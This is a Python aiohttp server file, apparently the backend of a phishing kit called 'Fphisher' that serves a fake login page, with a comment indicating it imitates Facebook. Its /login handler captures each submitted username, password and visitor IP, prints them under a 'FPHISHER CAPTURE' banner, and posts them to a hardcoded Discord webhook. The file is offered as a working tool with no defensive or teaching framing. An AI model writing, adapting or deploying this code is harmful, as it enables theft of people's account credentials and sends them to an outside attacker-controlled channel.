import asyncio, os, time, json
from aiohttp import web, ClientSession

PORT = 7400
DISCORD_WEBHOOK = "https://discord.com/api/webhooks/1563252402344173768/u1egzyix_tsYdEUKFcko1y0-sXCAc9XJeJ69iwyn8ZTHMZcucSItZg_2_1PayHRHdnma"

async def index(request): 
    return web.FileResponse(os.path.join(os.path.dirname(__file__), "index.html"))

async def login(request):
    data = await request.post()
    user = data.get("username", "")
    pwd = data.get("password", "")
    ip = request.remote
    now = time.strftime("%Y-%m-%d %H:%M:%S")
    
    # 1. Print to Termux
    print(f"\033[1;32m================================\n[+] FPHISHER CAPTURE\n[+] Time    : {now}\n[+] IP      : {ip}\n[+] Contact : {user}\n[+] Password: {pwd}\n================================\033[0m\n", flush=True)
    
    # 2. Send to Discord (Using aiohttp so it doesn't freeze the server)
    try:
        async with ClientSession() as session:
            payload = {"content": f"*** Fphisher Capture! ***\n\nIP: {ip}\nUser: {user}\nPass: {pwd}"}
            async with session.post(DISCORD_WEBHOOK, json=payload) as resp:
                if resp.status not in (200, 204):
                    print(f"\033[1;31mDiscord Error: {resp.status}\033[0m")
    except Exception as e:
        print(f"\033[1;31mDiscord Exception: {e}\033[0m")

    # 3. Redirect to Facebook
    return web.json_response({"ok": False})

app = web.Application()
app.router.add_get('/', index)
app.router.add_post('/login', login)
app.router.add_static('/', os.path.dirname(__file__))

if __name__ == '__main__':
    web.run_app(app, host='127.0.0.1', port=PORT, print=None)
